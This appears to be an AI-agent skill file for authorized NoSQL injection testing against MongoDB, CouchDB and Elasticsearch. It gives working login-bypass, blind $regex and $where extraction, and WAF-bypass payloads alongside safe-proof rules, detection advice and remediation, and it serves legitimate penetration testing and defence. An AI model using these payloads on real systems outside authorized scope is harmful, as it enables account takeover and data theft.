---
name: godmode-nosql-injection
description: "NoSQL injection for authorized web and API testing, MongoDB first: operator injection in JSON bodies, form and query-string arrays ($ne, $gt, $in, $regex, $where, $expr), syntax injection into string-built filters and $where JavaScript (duplicate-key precondition override, null-byte truncation), login bypass, blind $regex and time-based extraction, field-name discovery, server-side JavaScript sinks, Mongoose populate() $where RCE (CVE-2024-53900, CVE-2025-23061), LangChain/LangGraph MongoDB filter injection (CVE-2026-55253), CouchDB Mango and Elasticsearch query_string checks. Tools: Burp Suite, NoSQLMap. Load when a parameter, JSON field or cookie may reach a MongoDB-style query object. Do not use for SQL databases (godmode-sqli) or ORM field/relation leaks (godmode-orm-leak)."
version: "1.0.0"
last_verified: "2026-12-31"
category: web
surface: "Web application / API backed by a document store"
severity: high
difficulty: intermediate
triggers:
  - "nosql injection"
  - "nosqli"
  - "mongodb injection"
  - "operator injection"
  - "$ne login bypass"
  - "$where injection"
  - "mongoose populate"
  - "nosqlmap"
tags:
  - injection
  - nosql
  - mongodb
  - web
  - api
mitre:
  - T1190
cwe:
  - CWE-943
owasp:
  - "A03:2021"
  - "A05:2025"
  - "WSTG-INPV-05"
capec:
  - CAPEC-676
tools:
  - burp-suite
  - nosqlmap
  - interactsh
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-sqli
  - godmode-orm-leak
  - godmode-auth-bypass
  - godmode-api-security
  - godmode-rce
  - godmode-prototype-pollution
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — NoSQL injection"
    url: "https://portswigger.net/web-security/nosql-injection"
    kind: docs
  - title: "SensePost (Reino Mostert) — Getting rid of pre- and post-conditions in NoSQL injections"
    url: "https://sensepost.com/blog/2025/getting-rid-of-pre-and-post-conditions-in-nosql-injections/"
    date: "2025-03-11"
    kind: research
  - title: "OPSWAT — Technical discovery: Mongoose CVE-2025-23061 and CVE-2024-53900"
    url: "https://www.opswat.com/blog/technical-discovery-mongoose-cve-2025-23061-cve-2024-53900"
    date: "2025-02-20"
    kind: research
  - title: "CVE-2025-23061 — Mongoose nested $where in populate() match"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-23061"
    date: "2025-01-15"
    kind: cve
  - title: "CVE-2024-53900 — Mongoose $where in populate() match"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2024-53900"
    date: "2024-12-02"
    kind: cve
  - title: "CVE-2026-55253 — langgraph-checkpoint-mongodb / langgraph-store-mongodb operator injection"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2026-55253"
    date: "2026-09-14"
    kind: cve
  - title: "MongoDB Manual — $where (server-side JavaScript, javascriptEnabled)"
    url: "https://www.mongodb.com/docs/manual/reference/operator/query/where/"
    kind: docs
  - title: "MongoDB Manual — $expr"
    url: "https://www.mongodb.com/docs/manual/reference/operator/query/expr/"
    kind: docs
  - title: "Apache CouchDB — Mango query selectors"
    url: "https://docs.couchdb.org/en/stable/ddocs/mango.html"
    kind: docs
  - title: "Elastic — query_string query"
    url: "https://www.elastic.co/docs/reference/query-languages/query-dsl/query-dsl-query-string-query"
    kind: docs
  - title: "NoSQLMap"
    url: "https://github.com/codingo/NoSQLMap"
    kind: tool
  - title: "elttam — ORM Leaking More Than You Joined For (Express extended query parser, j: JSON cookies)"
    url: "https://www.elttam.com/blog/leaking-more-than-you-joined-for/"
    date: "2025-12-18"
    kind: research
---

# NoSQL Injection — MongoDB-Style Query Abuse

Document stores take queries as structured objects, not strings. The bug is usually not a broken quote but a **type confusion**: the app expects a string and the framework hands the driver an object such as `{"$ne": null}`, turning an equality check into an operator. The second family is **syntax injection**, where input is concatenated into a JSON filter string or a `$where` JavaScript expression. MongoDB dominates real findings; the same thinking applies to CouchDB Mango selectors and Elasticsearch query strings.

> **Authorization:** Only test parameters within a written, authorized scope. Login bypass and blind extraction touch real accounts and data: extract from a test account you own, and keep `$where`/`sleep` timing payloads short. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Fingerprint the stack**: Node/Express (`X-Powered-By`, `connect.sid`), Mongo-style ids (24 hex chars `ObjectId`), `_id` in JSON, error strings (`MongoServerError`, `CastError`, `BSON`).
2. **Map vectors**: JSON bodies, query strings and form bodies (array syntax), cookies (`j:` JSON cookies), GraphQL arguments, filter/search/sort APIs.
3. **Operator probe**: swap a string for `{"$ne":"x"}` or `param[$ne]=x` and compare with the baseline.
4. **Syntax probe**: send the fuzz string and a true/false pair; watch status, length and errors.
5. **Escalate**: login bypass, `$regex` or `$where` extraction, field-name discovery, `$where`/`$function` JavaScript reach.
6. **Check library CVEs**: Mongoose version (populate match), LangGraph MongoDB checkpointers.
7. **Prove safely** on a test account and report with remediation.

---

## Reconnaissance & Surface Mapping

```text
POST /login            {"username":"alice","password":"x"}          # classic
GET  /api/users?role=user&status=active                             # filter params
GET  /api/items?sort=price&filter={"category":"books"}             # raw JSON filter in a param
Cookie: token=j:{"id":"..."}                                        # Express cookie-parser JSON cookie
GraphQL: users(where: {email: "a@b"})                               # resolver passes object through
```

Signals that input becomes a query object: the API accepts nested JSON where a scalar is expected; `param[key]=v` changes behavior; responses echo `_id`/ObjectId; errors mention `Cast to string failed`.

How frameworks build objects from non-JSON input:

| Framework | Input | Becomes |
|---|---|---|
| Express with extended query parser (`qs`) | `user[$ne]=x` | `{user: {$ne: "x"}}` |
| PHP | `user[$ne]=x` | `['user' => ['$ne' => 'x']]` |
| Express `cookie-parser` | `Cookie: f=j:{"$ne":"x"}` | parsed JSON object |
| Any JSON API | `{"user":{"$ne":"x"}}` | object |

Express 4 uses the extended parser by default; Express 5 switched the default to the simple parser, but many apps still enable `extended` (elttam 2025-12-18). If the endpoint only takes form or query input, convert it: change to POST, set `Content-Type: application/json`, send the same fields as JSON with operators (PortSwigger Academy).

---

## Detection & Triage

### Operator injection

```http
POST /login
Content-Type: application/json

{"username":"alice","password":{"$ne":"invalid"}}
```

```text
username=alice&password[$ne]=invalid          # form / query string
```

Compare against `{"password":"invalid"}`. A login success, a different redirect, or a longer result set means the operator reached the driver. Also try `{"$gt":""}`, `{"$exists":true}`, `{"$in":["a","b"]}`.

### Syntax injection (string-built filters and `$where`)

```text
'"`{ ;$Foo} $Foo \xYZ                     # PortSwigger fuzz string; URL-encode for query strings
'                                           # break
\'                                          # escaped quote: confirms the break was syntax
' && 0 && 'x        vs   ' && 1 && 'x       # false / true pair inside a JS string context
'||'1'=='1                                  # override
```

Decision tree:

- Error or 500 on `'` but not on `\'` → string context in JavaScript or JSON. Use the true/false pair.
- Operator object changes results → operator injection. Go to extraction.
- Nothing changes → the driver may be casting (Mongoose schema types cast `{"$ne":..}` to string and throw `CastError`); try fields that are `Mixed`/untyped, or filter/sort endpoints.

### Detecting server-side JavaScript

```json
{"username":"alice","$where":"0"}
{"username":"alice","$where":"1"}
```

A difference between the two proves `$where` is evaluated. A timing check (`"$where":"sleep(3000)"`) is louder; use it only when the boolean pair is ambiguous. `sleep()` is available inside `$where` per the MongoDB manual.

---

## Exploitation

### Login bypass

```json
{"username":"admin","password":{"$ne":""}}
{"username":{"$ne":"invalid"},"password":{"$ne":"invalid"}}
{"username":{"$in":["admin","administrator","root"]},"password":{"$ne":""}}
{"username":{"$regex":"^adm"},"password":{"$ne":""}}
```

If the app checks the password hash in code (fetch by username, then bcrypt compare), operator injection on `password` fails; target the lookup instead (`username` operators to pick a different account, reset-token lookups).

### Blind extraction with `$regex`

```json
{"username":"admin","password":{"$regex":"^.*"}}       // baseline true
{"username":"admin","password":{"$regex":"^a.*"}}      // walk one char at a time
{"username":"admin","password":{"$regex":"^.{32}$"}}  // length first
```

Escape regex metacharacters in candidates (`.`, `$`, `^`, `+`, `?`, `(`, `[`, `\`). Script it with Burp Intruder or the loop in [arsenal](arsenal.md). The same works on reset tokens, API keys and MFA secrets stored in the same document.

### `$where` JavaScript extraction

```text
admin' && this.password[0] == 'a' || 'a'=='b
admin' && this.password.match(/\d/) || 'a'=='b
admin' && this.password.length == 32 || 'a'=='b
```

Field-name discovery when you do not know the schema:

```text
"$where":"Object.keys(this)[0].match('^.{0}a.*')"      # walk names of the document's keys
admin' && this.password!='          vs   admin' && this.foo!='     # existing vs non-existing field
```

Time-based variant (PortSwigger Academy) for when no response difference exists:

```text
admin'+function(x){var waitTill = new Date(new Date().getTime() + 5000);while((x.password[0]==="a") && waitTill > new Date()){};}(this)+'
admin'+function(x){if(x.password[0]==="a"){sleep(5000)};}(this)+'
```

### `$expr` (no JavaScript needed)

`$expr` lets a filter use aggregation expressions. If you can add a top-level key, it gives an always-true clause and a boolean oracle without `$where`:

```json
{"username":"admin","$expr":{"$eq":[1,1]}}
{"username":"admin","$expr":{"$eq":[{"$substrCP":["$password",0,1]},"a"]}}
```

When server-side JavaScript is enabled, `$expr` with `$function` runs JavaScript just like `$where` (MongoDB manual).

### Syntax injection: removing pre- and post-conditions (SensePost 2025)

Operator injection only changes the field you control; other clauses (`"status":"active"`, `"job":"IT"`) stay. When input is concatenated into a JSON string filter:

```text
","username":{"$ne":""},"$where":"1           # duplicate key: last value wins, trailing quote absorbed by $where
","username":{"$ne":""},"status":"active      # absorb the trailing quote with a harmless known field
```

Many JSON parsers, and MongoDB, keep the **last** value of a duplicate key, so the injected `username` overrides the original. Conditions that come *after* the injection point (for example a `password` field) could not be removed in that research.

In a `$where` string context:

```text
'||1||'x            # always true, trailing quote balanced
'||1%00             # null byte truncates the rest of the expression
'||'X
```

### Mongoose `populate()` match `$where` (CVE-2024-53900, CVE-2025-23061)

If user input reaches the `match` option of `populate()`, Mongoose sends the filter to MongoDB and also evaluates it locally with the `sift` library on the Node.js server, so a `$where` function runs in the application process (OPSWAT, 2025-02-20). CVE-2024-53900 (fixed 8.8.3) blocked top-level `$where`; CVE-2025-23061 nests `$where` under `$or` to bypass that check (affected before 6.13.6, 7.8.4 and 8.9.5). Test by:

1. Confirming the Mongoose version (`package.json`, lockfile, SBOM, error stack traces).
2. Finding an endpoint whose filter reaches a populated relation (`?populateMatch=...`, `include`/`expand` style APIs).
3. Proving evaluation with a harmless boolean or timing expression inside `$or` → `$where`, never a command.

### LangChain / LangGraph MongoDB filters (CVE-2026-55253)

`langgraph-checkpoint-mongodb` before 0.3.0 and `langgraph-store-mongodb` before 0.4.0 (and `langchain-mongodb` before 0.4.0) passed filter dictionaries into MongoDB queries without rejecting `$`-prefixed keys. Where an AI agent API exposes `list`/`search` filters (HTTP params, body fields or tool arguments), `{"thread_id":{"$regex":".*"}}`-style filters can cross tenant boundaries. Check the deployed package versions first; prove with your own two test tenants. Pair with `godmode-llm-security` when the filter arrives via tool arguments.

### Other document stores (recon checklist)

| Store | Injection surface | Notes |
|---|---|---|
| CouchDB Mango (`/_find`) | selector objects | Supports `$ne`, `$gt`, `$regex` (PCRE-based), `$or`, `$exists`; same operator-injection logic as Mongo |
| Elasticsearch / OpenSearch | user text placed in a `query_string` query | Lucene syntax gives field targeting (`status:active`), wildcards and `/regex/`; leading wildcards are allowed by default. Elastic recommends `simple_query_string` or `match` for search boxes |

Elasticsearch `query_string` abuse looks like `*`, `role:admin`, `password:/a.*/` from a search box: it is a data-exposure issue when hidden fields are indexed and searchable.

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2026-09 | CVE-2026-55253 operator injection in MongoDB checkpointers/stores | langgraph-checkpoint-mongodb < 0.3.0, langgraph-store-mongodb < 0.4.0, langchain-mongodb < 0.4.0 | Cross-tenant data exposure via `$regex`/`$where` in filters (CVE record, CWE-943) |
| 2025-03 | Duplicate-key precondition removal, `$where` null-byte truncation | String-built JSON filters, `$where` | SensePost 2025-03-11 |
| 2025-02 | Mongoose populate match `$where` evaluated by `sift` in Node.js | Mongoose < 8.8.3 (CVE-2024-53900); < 6.13.6 / 7.8.4 / 8.9.5 (CVE-2025-23061) | OPSWAT 2025-02-20; NVD lists CVSS 9.0-9.1 |
| 2025-12 | Express extended query parser and `j:` JSON cookies still turn strings into objects | Express 4 default, Express 5 opt-in | elttam 2025-12-18 (shared root cause with ORM leaks) |
| ongoing | Field-name discovery with `Object.keys(this)` and `$where` timing | MongoDB with server-side JS enabled | PortSwigger Academy |

Verify each CVE's affected range in the advisory before reporting; do not cite from memory.

---

## WAF / Filter / Defense Bypass

- **Encoding the operator key**: `password%5B%24ne%5D=x` (URL-encoded `[$ne]`); some filters block `$ne` in JSON but not in form arrays, or the other way round. Send the same operator through JSON, query string, form body and `j:` cookie.
- **Equivalent operators**: if `$ne` is blocked, use `$gt:""`, `$nin:[]`, `$regex:".*"`, `$exists:true`, `$not:{"$eq":"x"}`.
- **Unicode-escaped keys in JSON**: `{"password":{"\u0024ne":"x"}}` — JSON parsers decode `\u0024` to `$` after a naive string filter has looked at the raw body.
- **Mongo sanitizers**: `express-mongo-sanitize`-style middleware strips keys starting with `$` or containing `.`; check whether it covers `req.query`, `req.body`, `req.params` **and** cookies and headers, and whether nested arrays are walked.
- **Schema casting**: Mongoose casts to the schema type; look for fields typed `Mixed`, `Object` or `[]`, aggregation pipelines built from input, and `strictQuery: false`.

More variants and the extraction script are in [arsenal](arsenal.md). Cross-surface encoding tricks: `godmode-waf-bypass`.

---

## Proving Impact (Safe PoC)

- **Login bypass:** log in as a test account you created with `{"$ne":""}` as the password; show that the real password was never sent. Do not log in as real users.
- **Extraction:** recover the first 6-8 characters of *your own* reset token or a planted canary value with `$regex`, then stop. Show the oracle (true/false response pair).
- **Server-side JS:** a `$where:"1"` vs `$where:"0"` pair, or a single 2-3 s `sleep`, repeated against a 0 s baseline.
- **Mongoose / LangGraph CVEs:** version evidence plus a boolean or timing proof. Never run `child_process` or OS commands; hand any RCE question to the program first (`godmode-rce`).

---

## Detection / Defender View

- **HTTP logs / WAF:** `$ne`, `$gt`, `$regex`, `$where`, `$expr`, `$function` (raw or URL-encoded `%24`) in parameter names or JSON keys; `[$` in query strings; bursts of near-identical login or search requests whose `$regex` prefix grows one character at a time.
- **Application logs:** Mongoose `CastError` spikes, `MongoServerError` with `$where` parse failures, `j:` prefixed cookies on endpoints that never set them.
- **Database:** enable MongoDB profiling (`db.setProfilingLevel`) on sensitive collections and alert on queries containing `$where`/`$function` from the application user, or on `COLLSCAN` regex scans of credential fields. Atlas and self-managed audit logs can capture the filter shape.
- **Hunt:** login successes where the request body had an object-typed password; response-time outliers on search endpoints (time-based extraction); `sleep` in profiler output.

## Remediation

- **Enforce types before querying**: reject anything that is not a string/number where a scalar is expected (`typeof x === "string"`, Joi/Zod/Pydantic schemas). This single check kills operator injection.
- **Strip or reject `$`-prefixed and dotted keys** from all user-controlled objects (body, query, params, cookies), recursively. Prefer rejection over silent stripping so tests notice.
- **Never build filters by string concatenation** and never pass raw user objects into `find()`, `populate({match})`, aggregation pipelines or store `list()/search()` filters.
- **Disable server-side JavaScript** when not needed: `security.javascriptEnabled: false` or `--noscripting` on `mongod` and `mongos`, which stops `$where`, `$function`, `$accumulator` and `mapReduce`.
- **Patch libraries**: Mongoose ≥ 8.9.5 (or 7.8.4 / 6.13.6 lines), langgraph-checkpoint-mongodb ≥ 0.3.0, langgraph-store-mongodb ≥ 0.4.0, langchain-mongodb ≥ 0.4.0.
- **Use the simple query parser** in Express (`app.set('query parser', 'simple')`) and avoid JSON cookies unless required.
- **Least privilege** for the application's database user; keep credentials and tokens hashed so extraction yields nothing reusable.

## Engagement Cheatsheet

```bash
# 1. operator probe (JSON and form)
curl -s -X POST https://t/login -H 'Content-Type: application/json' \
  -d '{"username":"tester1","password":{"$ne":"x"}}' -o /dev/null -w '%{http_code} %{size_download}\n'
curl -s -X POST https://t/login -d 'username=tester1&password[$ne]=x' -o /dev/null -w '%{http_code} %{size_download}\n'
# 2. syntax probe: '  then  \'  then  ' && 1 && 'x  vs  ' && 0 && 'x
# 3. JS reach: {"$where":"1"} vs {"$where":"0"}
# 4. blind $regex walk on your own token (script in arsenal.md)
# 5. versions: mongoose, langgraph-*-mongodb in package-lock / requirements
```

## Pitfalls & OPSEC

- A login "bypass" that only works because the test account's password is empty or `null` is a false positive; use a real password on the test account.
- `$regex` on large collections without an index is a collection scan: keep prefixes anchored (`^`) and throttle.
- Time-based `$where` loops hold a server thread; keep delays at 2-5 s and repeat against a baseline.
- Atlas and hardened deployments often disable server-side JavaScript; a missing `$where` signal does not rule out operator injection.
- NoSQLMap is Python 2 era and its web attacks are GET-focused; expect to do JSON-body work by hand or with Burp.

## Key References

- CWE-943; CAPEC-676; OWASP A03:2021 / A05:2025; WSTG-INPV-05 (05.6 Testing for NoSQL Injection in v4.2); ATT&CK T1190.
- PortSwigger Academy — NoSQL injection — https://portswigger.net/web-security/nosql-injection
- SensePost — Getting rid of pre- and post-conditions in NoSQL injections (2025-03-11) — https://sensepost.com/blog/2025/getting-rid-of-pre-and-post-conditions-in-nosql-injections/
- OPSWAT — Mongoose CVE-2025-23061 / CVE-2024-53900 (2025-02-20) — https://www.opswat.com/blog/technical-discovery-mongoose-cve-2025-23061-cve-2024-53900
- NVD — CVE-2024-53900, CVE-2025-23061, CVE-2026-55253 — https://nvd.nist.gov/vuln/detail/CVE-2025-23061 · https://nvd.nist.gov/vuln/detail/CVE-2024-53900 · https://nvd.nist.gov/vuln/detail/CVE-2026-55253
- MongoDB manual — `$where` and `$expr` — https://www.mongodb.com/docs/manual/reference/operator/query/where/ · https://www.mongodb.com/docs/manual/reference/operator/query/expr/
- CouchDB Mango selectors — https://docs.couchdb.org/en/stable/ddocs/mango.html ; Elastic `query_string` — https://www.elastic.co/docs/reference/query-languages/query-dsl/query-dsl-query-string-query
- elttam — ORM Leaking More Than You Joined For (2025-12-18) — https://www.elttam.com/blog/leaking-more-than-you-joined-for/
- NoSQLMap — https://github.com/codingo/NoSQLMap
